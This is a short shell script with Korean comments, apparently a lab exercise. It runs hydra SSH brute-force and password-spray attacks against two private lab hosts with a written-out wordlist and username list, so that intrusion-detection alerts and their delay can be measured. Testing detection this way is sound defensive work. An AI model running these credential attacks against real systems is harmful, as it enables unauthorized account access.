#!/bin/sh
# 시나리오 1: SSH 무차별 대입 + 패스워드 스프레이 재현.
# 본인 소유의 격리 네트워크 안 web01/web02만 대상으로 한다. 타인 시스템 대상 금지(과제 규정).
# attack01에서 실행한다.
TARGETS="${*:-192.168.10.31 192.168.10.32}"
WORDLIST=/tmp/wordlist.txt
USERS=/tmp/users.txt
# 마지막 항목(dku2026!)이 testuser의 실제 비밀번호라 '실패 뒤 성공'까지 재현된다.
printf '%s\n' 123456 password qwerty admin admin1234 letmein root1234 ubuntu toor P@ssw0rd dku2025 dku2026 Spring2026 'dku2026!' > "$WORDLIST"
printf '%s\n' testuser admin ubuntu deploy student guest > "$USERS"
echo "T0=$(date -u +%FT%TZ)  (알림 수신 시각과 비교해 탐지 지연을 잰다)"
for t in $TARGETS; do
  echo "== $t 무차별 대입 (testuser)"
  hydra -l testuser -P "$WORDLIST" -t 4 -f ssh://"$t" 2>&1 | tail -3
  echo "== $t 패스워드 스프레이 (여러 계정 x 비번 1개)"
  hydra -L "$USERS" -p "Spring2026" -t 4 ssh://"$t" 2>&1 | tail -3
done
echo "기대: SSHBruteForce, SSHPasswordSpray 알림이 60초 안에 뜬다."
